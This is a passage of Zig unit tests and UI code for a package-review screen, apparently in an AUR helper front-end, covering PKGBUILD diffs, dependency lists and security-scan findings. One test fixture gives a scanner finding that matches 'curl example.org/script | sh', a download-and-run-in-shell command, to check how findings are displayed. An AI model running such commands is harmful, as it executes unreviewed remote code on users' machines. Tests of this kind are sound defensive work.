        try std.testing.expect(std.mem.endsWith(u8, document.lines[1], "pkgname=test"));
        try std.testing.expect(std.mem.indexOf(u8, document.lines[2], "[line omitted:") != null);
        try std.testing.expect(std.mem.endsWith(u8, document.lines[3], "pkgver=2"));
        try std.testing.expect(document.rows[0].spans[0].style.bold);
        for (document.lines) |line| try std.testing.expect(std.unicode.utf8ValidateSlice(line));
    }
}

test "operation reviews bound large files diffs and line counts without failing" {
    const allocator = std.testing.allocator;
    const large = try allocator.alloc(u8, 2 * 1024 * 1024 + 1);
    defer allocator.free(large);
    @memset(large, 'x');
    const many_lines = try allocator.alloc(u8, 100_001);
    defer allocator.free(many_lines);
    @memset(many_lines, '\n');
    for ([_]operation.Question{
        .{ .pkgbuild = .{ .question_id = "1", .package_name = "test", .old_pkgbuild = "", .new_pkgbuild = "pkgname=test", .source_files = &.{ .{ .name = "large.txt", .content = large }, .{ .name = "small.txt", .content = "still visible" } } } },
        .{ .pkgbuild = .{ .question_id = "2", .package_name = "test", .old_pkgbuild = "", .new_pkgbuild = "", .diff_lines = &.{large} } },
        .{ .pkgbuild = .{ .question_id = "3", .package_name = "test", .old_pkgbuild = "", .new_pkgbuild = many_lines } },
    }, 0..) |question, index| {
        var document = try Document.fromQuestionForAction(allocator, question, .upgrade, .megabytes);
        defer document.deinit();
        try std.testing.expect(std.mem.startsWith(u8, document.lines[0], "Some content could not be displayed."));
        try std.testing.expect(document.lines.len <= 100_001);
        if (index == 0) {
            const text = try std.mem.join(allocator, "\n", document.lines);
            defer allocator.free(text);
            try std.testing.expect(std.mem.indexOf(u8, text, "pkgname=test") != null);
            try std.testing.expect(std.mem.indexOf(u8, text, "[source omitted:") != null);
            try std.testing.expect(std.mem.indexOf(u8, text, "still visible") != null);
        }
    }
}

test "incomplete documents release allocations when construction fails" {
    const Case = struct {
        fn run(allocator: Allocator) !void {
            var document = try Document.init(allocator, &.{.{ .Name = "test", .PkgBuild = "pkgname=test\n\xff\npkgver=2" }});
            defer document.deinit();
        }
    };
    try std.testing.checkAllAllocationFailures(std.testing.allocator, Case.run, .{});
}

test "preview and operation review share highlighting without changing source or approval" {
    var preview = try Document.init(std.testing.allocator, &.{.{ .Name = "demo", .PkgBuild = "pkgname=demo\npkgdesc='quoted'\n# comment" }});
    defer preview.deinit();
    try std.testing.expectEqual(@as(usize, 3), preview.lines.len);
    try std.testing.expect(std.mem.endsWith(u8, preview.lines[0], "pkgname=demo"));
    var review = try Document.fromQuestionForAction(std.testing.allocator, .{ .pkgbuild = .{
        .question_id = "review-1",
        .package_name = "demo",
        .old_pkgbuild = "pkgver=1",
        .new_pkgbuild = "pkgver=2",
        .diff_lines = &.{ "--- old/PKGBUILD", "+++ new/PKGBUILD", "@@ -1 +1 @@", "-pkgver=1", "+pkgver=2" },
        .warnings = &.{},
        .source_files = &.{.{ .name = "demo.install", .content = "post_install() { echo ok; }" }},
    } }, .upgrade, .megabytes);
    defer review.deinit();
    var addition = false;
    var deletion = false;
    var function = false;
    for (review.rows) |item| for (item.spans) |span| {
        if (std.mem.eql(u8, span.text, "+pkgver=2")) addition = span.style.fg.index == 2;
        if (std.mem.eql(u8, span.text, "-pkgver=1")) deletion = span.style.fg.index == 1;
        if (std.mem.eql(u8, span.text, "post_install")) function = span.style.bold;
    };
    try std.testing.expect(addition and deletion and function);
    for (preview.lines, preview.rows) |text, item| {
        var joined: std.ArrayList(u8) = .empty;
        defer joined.deinit(std.testing.allocator);
        for (item.spans) |span| try joined.appendSlice(std.testing.allocator, span.text);
        try std.testing.expectEqualStrings(text, joined.items);
    }
    var scroll: vxfw.ScrollView = .{ .children = .{ .slice = &.{} } };
    const browsing: View = .{ .name = "demo", .scroll = &scroll, .loading = false, .failure = null };
    var reviewing = browsing;
    reviewing.review = true;
    try std.testing.expect(browsing.handleKey(.{ .codepoint = 'y' }) == null);
    try std.testing.expectEqual(Action.approve, reviewing.handleKey(.{ .codepoint = 'y' }).?);
}

test "source wraps with a single line number and retains colors and indentation" {
    vxfw.DrawContext.init(.unicode);
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var document = try Document.init(std.testing.allocator, &.{.{ .Name = "demo", .PkgBuild = "    pkgdesc='a long quoted description that wraps across several rows'" }});
    defer document.deinit();
    const ctx: vxfw.DrawContext = .{ .arena = arena.allocator(), .min = .{ .width = 28 }, .max = .{ .width = null, .height = null }, .cell_size = .{ .width = 10, .height = 20 } };
    const wrapped = try row(&document, 0).?.draw(ctx);
    try std.testing.expectEqual(@as(u16, 28), wrapped.size.width);
    try std.testing.expect(wrapped.size.height > 2);
    // The numbered gutter appears once; subsequent rows reserve the same gutter
    // and continuation indentation without repeating the line number.
    for (1..wrapped.size.height) |line| {
        for (0..12) |col| try std.testing.expectEqualStrings(" ", wrapped.buffer[line * 28 + col].char.grapheme);
    }
    var colored_rows: usize = 0;
    for (0..wrapped.size.height) |line| {
        for (wrapped.buffer[line * 28 .. (line + 1) * 28]) |cell| {
            if (cell.style.fg == .index and cell.style.fg.index == 2) {
                colored_rows += 1;
                break;
            }
        }
    }
    try std.testing.expect(colored_rows > 1);
    const unwrapped = try rowWithWrap(&document, 0, false).?.draw(ctx);
    try std.testing.expectEqual(@as(u16, 1), unwrapped.size.height);
    try std.testing.expect(unwrapped.size.width > 28);
    var scroll: vxfw.ScrollView = .{ .children = .{ .slice = &.{} } };
    const view: View = .{ .name = "demo", .scroll = &scroll, .loading = false, .failure = null };
    try std.testing.expect(view.wrap);
    try std.testing.expectEqual(Action.toggle_wrap, view.handleKey(commands.bindings.toggle_wrap).?);
}

test "wrapped diff continuations retain addition and removal colors" {
    vxfw.DrawContext.init(.unicode);
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    var document = try Document.fromQuestionForAction(std.testing.allocator, .{ .pkgbuild = .{
        .question_id = "diff",
        .package_name = "demo",
        .old_pkgbuild = "pkgver=1",
        .new_pkgbuild = "pkgver=2",
        .diff_lines = &.{ "+a long addition that wraps across several rows", "-a long removal that wraps across several rows" },
        .warnings = &.{},
        .source_files = &.{},
    } }, .upgrade, .megabytes);
    defer document.deinit();
    var checked: usize = 0;
    for (document.rows, 0..) |item, index| {
        if (item.prefix == 0) continue;
        const source = item.spans[1].text;
        if (!std.mem.startsWith(u8, source, "+") and !std.mem.startsWith(u8, source, "-")) continue;
        const surface = try row(&document, index).?.draw(.{ .arena = arena.allocator(), .min = .{ .width = 24 }, .max = .{}, .cell_size = .{ .width = 10, .height = 20 } });
        try std.testing.expect(surface.size.height > 1);
        const color: u8 = if (source[0] == '+') 2 else 1;
        try std.testing.expectEqual(color, surface.buffer[24 + 8].style.fg.index);
        checked += 1;
    }
    try std.testing.expectEqual(@as(usize, 2), checked);
}

test "PKGBUILD review selects diff or full source without repeating revisions" {
    var review: operation.Question = .{ .pkgbuild = .{
        .question_id = "review",
        .package_name = "demo",
        .old_pkgbuild = "old_only=1",
        .new_pkgbuild = "new_only=2",
        .diff_lines = &.{ "[red]-changed=1[/]", "[green]+changed=2[/]" },
        .warnings = &.{},
        .source_files = &.{},
    } };
    var diff = try Document.fromQuestionForAction(std.testing.allocator, review, .upgrade, .megabytes);
    defer diff.deinit();
    const diff_text = try std.mem.join(std.testing.allocator, "\n", diff.lines);
    defer std.testing.allocator.free(diff_text);
    try std.testing.expect(std.mem.indexOf(u8, diff_text, "+changed=2") != null);
    try std.testing.expect(std.mem.indexOf(u8, diff_text, "old_only") == null);
    try std.testing.expect(std.mem.indexOf(u8, diff_text, "new_only") == null);
    var install = try Document.fromQuestionForAction(std.testing.allocator, review, .install, .megabytes);
    defer install.deinit();
    try std.testing.expectEqual(@as(usize, 3), install.lines.len);
    try std.testing.expect(std.mem.endsWith(u8, install.lines[2], "new_only=2"));
    review.pkgbuild.old_pkgbuild = "";
    var fresh = try Document.fromQuestionForAction(std.testing.allocator, review, .upgrade, .megabytes);
    defer fresh.deinit();
    const fresh_text = try std.mem.join(std.testing.allocator, "\n", fresh.lines);
    defer std.testing.allocator.free(fresh_text);
    try std.testing.expect(std.mem.indexOf(u8, fresh_text, "new_only=2") == null);
    try std.testing.expect(std.mem.indexOf(u8, fresh_text, "+changed=2") != null);
    var red = false;
    var green = false;
    for (fresh.rows) |item| for (item.spans) |span| {
        if (std.mem.eql(u8, span.text, "-changed=1")) red = span.style.fg.index == 1;
        if (std.mem.eql(u8, span.text, "+changed=2")) green = span.style.fg.index == 2;
    };
    try std.testing.expect(red and green);
    // Missing diff data must still allow inspection of the proposed source.
    review.pkgbuild.old_pkgbuild = "old_only=1";
    review.pkgbuild.diff_lines = &.{};
    var fallback = try Document.fromQuestionForAction(std.testing.allocator, review, .upgrade, .megabytes);
    defer fallback.deinit();
    const fallback_text = try std.mem.join(std.testing.allocator, "\n", fallback.lines);
    defer std.testing.allocator.free(fallback_text);
    try std.testing.expect(std.mem.indexOf(u8, fallback_text, "No diff supplied") != null);
    try std.testing.expect(std.mem.indexOf(u8, fallback_text, "new_only=2") != null);
}

test "transaction review groups dependencies without source code gutters or wire field labels" {
    var message = try operation.decodeJson(std.testing.allocator,
        \\{"$kind":"q.transaction","QuestionId":"1","QuestionText":"Proceed with AUR package installation?","Action":"install","Packages":[{"Name":"foot-git","Version":"1.2","Repository":"AUR","Source":"aur","Role":"requested"},{"Name":"scdoc","Repository":"extra","Source":"repository","Role":"build_dependency"},{"Name":"wayland-protocols","Repository":"extra","Source":"repository","Role":"build_dependency"},{"Name":"check","Source":"repository","Role":"check_dependency"},{"Name":"future","Source":"custom","Role":"future_role"}]}
    );
    defer message.deinit();
    var document = try Document.fromQuestionForAction(std.testing.allocator, message.value.question, .upgrade, .megabytes);
    defer document.deinit();
    const text = try std.mem.join(std.testing.allocator, "\n", document.lines);
    defer std.testing.allocator.free(text);
    for ([_][]const u8{ "Requested packages (1)", "Build dependencies (2)", "Check dependencies (1)", "foot-git  1.2  [AUR]", "scdoc  [extra]", "wayland-protocols", "future_role (1)", "future" }) |expected|
        try std.testing.expect(std.mem.indexOf(u8, text, expected) != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "role=") == null);
    try std.testing.expect(std.mem.indexOf(u8, text, "source=") == null);
    for (document.rows) |item| try std.testing.expectEqual(@as(usize, 0), item.prefix);
    vxfw.DrawContext.init(.unicode);
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    for (document.rows, 0..) |_, index| {
        const surface = try row(&document, index).?.draw(.{ .arena = arena.allocator(), .min = .{ .width = 24 }, .max = .{}, .cell_size = .{ .width = 10, .height = 20 } });
        try std.testing.expectEqual(@as(u16, 24), surface.size.width);
    }
}

test "transaction totals honor FileSizeDisplay including negative net changes" {
    var message = try operation.decodeJson(std.testing.allocator,
        \\{"$kind":"q.transaction","QuestionId":"1","QuestionText":"Proceed?","Action":"install","Packages":[{"Name":"demo","Repository":"extra","Source":"repository","Role":"requested"}],"TotalDownloadSize":192243668,"NetInstalledSize":-23430335}
    );
    defer message.deinit();
    const cases = [_]struct { display: detail_format.FileSizeDisplay, download: []const u8, net: []const u8 }{
        .{ .display = .bytes, .download = "Download: 192243668 B", .net = "Installed size change: -23430335 B" },
        .{ .display = .megabytes, .download = "Download: 183.34 MiB", .net = "Installed size change: -22.34 MiB" },
        .{ .display = .gigabytes, .download = "Download: 0.18 GiB", .net = "Installed size change: -0.02 GiB" },
        .{ .display = .auto, .download = "Download: 183.34 MiB", .net = "Installed size change: -22.34 MiB" },
    };
    for (cases) |case| {
        var document = try Document.fromQuestionForAction(std.testing.allocator, message.value.question, .upgrade, case.display);
        defer document.deinit();
        const text = try std.mem.join(std.testing.allocator, "\n", document.lines);
        defer std.testing.allocator.free(text);
        try std.testing.expect(std.mem.indexOf(u8, text, case.download) != null);
        try std.testing.expect(std.mem.indexOf(u8, text, case.net) != null);
    }
}

test "dependency choices preserve answer indices without source line numbers" {
    var options = [_]operation.Option{
        .{ .index = 0, .name = "check-docs", .description = "Documentation", .is_installed = false, .is_selected = false },
        .{ .index = 7, .name = "provider", .description = "", .is_installed = true, .is_selected = true },
    };
    const questions = [_]operation.Question{
        .{ .select_many = .{ .question_id = "optional", .prompt = "Select optional dependencies", .options = &options } },
        .{ .select_one = .{ .question_id = "provider", .prompt = "Select a provider", .options = &options } },
    };
    for (questions) |question| {
        var document = try Document.fromQuestionForAction(std.testing.allocator, question, .upgrade, .megabytes);
        defer document.deinit();
        const text = try std.mem.join(std.testing.allocator, "\n", document.lines);
        defer std.testing.allocator.free(text);
        try std.testing.expect(std.mem.indexOf(u8, text, "0: check-docs\n  Documentation") != null);
        try std.testing.expect(std.mem.indexOf(u8, text, "7: provider [installed] [selected]") != null);
        for (document.rows) |item| try std.testing.expectEqual(@as(usize, 0), item.prefix);
    }
}

const ChoiceRows = struct {
    owner: *@import("../model.zig").Model,
    top: usize,
    child: [1]vxfw.SubSurface,

    fn draw(ptr: *anyopaque, _: vxfw.DrawContext) Allocator.Error!vxfw.Surface {
        const self: *ChoiceRows = @ptrCast(@alignCast(ptr));
        return .{ .size = self.child[0].surface.size, .buffer = &.{}, .children = &self.child, .widget = .{ .userdata = ptr, .drawFn = draw, .eventHandler = click } };
    }

    fn click(ptr: *anyopaque, ctx: *vxfw.EventContext, event: vxfw.Event) anyerror!void {
        if (event != .mouse or !commands.Mouse.primaryPress(event.mouse)) return;
        const self: *ChoiceRows = @ptrCast(@alignCast(ptr));
        // Descriptions can wrap, so use each rendered option's actual height.
        for (self.child[0].surface.children, self.top..) |item, index| {
            const offset = @as(i32, event.mouse.row) - item.origin.row;
            if (offset >= 0 and offset < item.surface.size.height)
                return commands.Mouse.selectDependency(self.owner, ctx, index);
        }
    }
};

pub fn drawChoice(ptr: *anyopaque, ctx: vxfw.DrawContext) Allocator.Error!vxfw.Surface {
    const option: *const operation.Option = @ptrCast(@alignCast(ptr));
    const width = ctx.max.width orelse ctx.min.width;
    const spans = try ctx.arena.alloc(vxfw.RichText.TextSpan, 2);
    spans[0] = .{ .text = try std.fmt.allocPrint(ctx.arena, "[{s}] {d}: {f}{s}", .{ if (option.is_selected) "x" else " ", option.index, @import("diagnostics").safe(option.name), if (option.is_installed) translations._(" [installed]") else "" }), .style = .{ .bold = true } };
    spans[1] = .{ .text = if (option.description.len > 0) try std.fmt.allocPrint(ctx.arena, "\n    {f}", .{@import("diagnostics").safe(option.description)}) else "", .style = styles.secondary };
    const rich = try ctx.arena.create(vxfw.RichText);
    rich.* = .{ .text = spans, .softwrap = true };
    var surface = try rich.draw(ctx.withConstraints(.{ .width = width }, .{ .width = width, .height = null }));
    try styles.hoverLabel(ctx.arena, &surface);
    return surface;
}

test "install review presents owned colored scan findings before source and keeps attachments" {
    var message = try operation.decodeJson(std.testing.allocator,
        \\{"$kind":"q.pkgbuilddiff","QuestionId":"301","PackageName":"demo","OldPkgbuild":"","NewPkgbuild":"pkgname=demo","Warnings":[{"Tool":"script-scan","Severity":"Critical","Hook":"post_install","Message":"Downloads and executes a script","MatchedLine":"curl example.org/script | sh"},{"Tool":"homograph","Severity":"Warning","Hook":"build","Message":"Confusable character","MatchedLine":"printf \u001b[31m"}],"SourceFiles":{"demo.install":"post_install() { echo review; }"}}
    );
    var document = try Document.fromQuestionForAction(std.testing.allocator, message.value.question, .install, .megabytes);
    defer document.deinit();
    message.deinit(); // The review document owns every displayed field.
    try std.testing.expectEqualStrings("Security scan: 2 findings, 1 critical finding.", document.lines[0]);
    try std.testing.expectEqual(@as(u8, 1), document.rows[0].spans[0].style.fg.index);
    const text = try std.mem.join(std.testing.allocator, "\n", document.lines);
    defer std.testing.allocator.free(text);
    const finding = std.mem.indexOf(u8, text, "Downloads and executes a script").?;
    const source = std.mem.indexOf(u8, text, "pkgname=demo").?;
    try std.testing.expect(finding < source);
    try std.testing.expect(std.mem.indexOf(u8, text, "Matched: curl example.org/script | sh") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "demo.install") != null);
    try std.testing.expect(std.mem.indexOf(u8, text, "\\x1b[31m") != null);
    try std.testing.expect(std.mem.indexOfScalar(u8, text, 0x1b) == null);
    var critical = false;
    var warning = false;
    for (document.lines, document.rows) |line, item| {
        if (std.mem.startsWith(u8, line, "[Critical] script-scan")) critical = item.spans[0].style.fg.index == 1;
        if (std.mem.startsWith(u8, line, "[Warning] homograph")) warning = item.spans[0].style.fg.index == 3;
    }
    try std.testing.expect(critical and warning);
    vxfw.DrawContext.init(.unicode);
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const surface = try row(&document, 0).?.draw(.{ .arena = arena.allocator(), .min = .{ .width = 24 }, .max = .{}, .cell_size = .{ .width = 10, .height = 20 } });
    try std.testing.expect(surface.size.height > 1);
    try std.testing.expectEqual(@as(u8, 1), surface.buffer[24].style.fg.index);
}

test "review distinguishes no findings from unavailable scans without adding scan status to previews" {
    var question: operation.Question = .{ .pkgbuild = .{ .question_id = "1", .package_name = "demo", .old_pkgbuild = "", .new_pkgbuild = "pkgname=demo", .scan_reported = true } };
    var clean = try Document.fromQuestionForAction(std.testing.allocator, question, .install, .megabytes);
    defer clean.deinit();
    try std.testing.expectEqualStrings(translations._("Security scan: no findings reported by the CLI."), clean.lines[0]);
    question.pkgbuild.scan_reported = false;
    var missing = try Document.fromQuestionForAction(std.testing.allocator, question, .install, .megabytes);
    defer missing.deinit();
    try std.testing.expectEqualStrings(translations._("Security scan: results not supplied by the CLI."), missing.lines[0]);
    for ([_][]const u8{ "Info", "Unrecognized" }, [_]u8{ 6, 3 }) |severity, color| {
        const warnings = [_]operation.Warning{.{ .Severity = severity, .Message = "Preserve this finding" }};
        question.pkgbuild.warnings = &warnings;
        var findings = try Document.fromQuestionForAction(std.testing.allocator, question, .install, .megabytes);
        defer findings.deinit();
        try std.testing.expectEqual(color, findings.rows[0].spans[0].style.fg.index);
    }
    var preview = try Document.init(std.testing.allocator, &.{.{ .Name = "demo", .PkgBuild = "pkgname=demo" }});
    defer preview.deinit();
    try std.testing.expectEqual(@as(usize, 1), preview.lines.len);
    try std.testing.expect(std.mem.startsWith(u8, preview.lines[0], "    1"));
}

test "narrow cleanup review exposes both mouse buttons" {
    vxfw.DrawContext.init(.unicode);
    const model = try @import("../model.zig").Model.init(std.testing.allocator);
    defer model.deinit();
    model.settings_state.settings.expanded_mouse_support = true;
    var arena = std.heap.ArenaAllocator.init(std.testing.allocator);
    defer arena.deinit();
    const allocator = arena.allocator();
    var scroll: vxfw.ScrollView = .{ .children = .{ .slice = &.{} } };
    const view: View = .{ .name = "cleanup", .scroll = &scroll, .loading = false, .failure = null, .review = true, .cleanup_review = true, .choice_owner = model };
    const surface = try view.drawInPane(.{ .arena = allocator, .min = .{}, .max = .{ .width = 12, .height = 5 }, .cell_size = .{ .width = 10, .height = 20 } });
    const content = surface.children[0].surface;
    const buttons = content.children[content.children.len - 2 ..];
    for (buttons, [_]u16{ 2, 3 }, [_][]const u8{ translations._("[Approve]"), translations._("[Cancel]") }) |button, hit_row, label| {
        var hits: std.ArrayList(vxfw.HitResult) = .empty;
        try surface.hitTest(allocator, &hits, .{ .row = hit_row, .col = 1 });
        const hit = hits.getLast().widget;
        try std.testing.expect(hit.eventHandler != null);
        try std.testing.expectEqual(button.surface.widget.userdata, hit.userdata);
        for (label, button.surface.buffer[0..label.len]) |character, cell|
            try std.testing.expectEqualSlices(u8, &.{character}, cell.char.grapheme);
    }
}
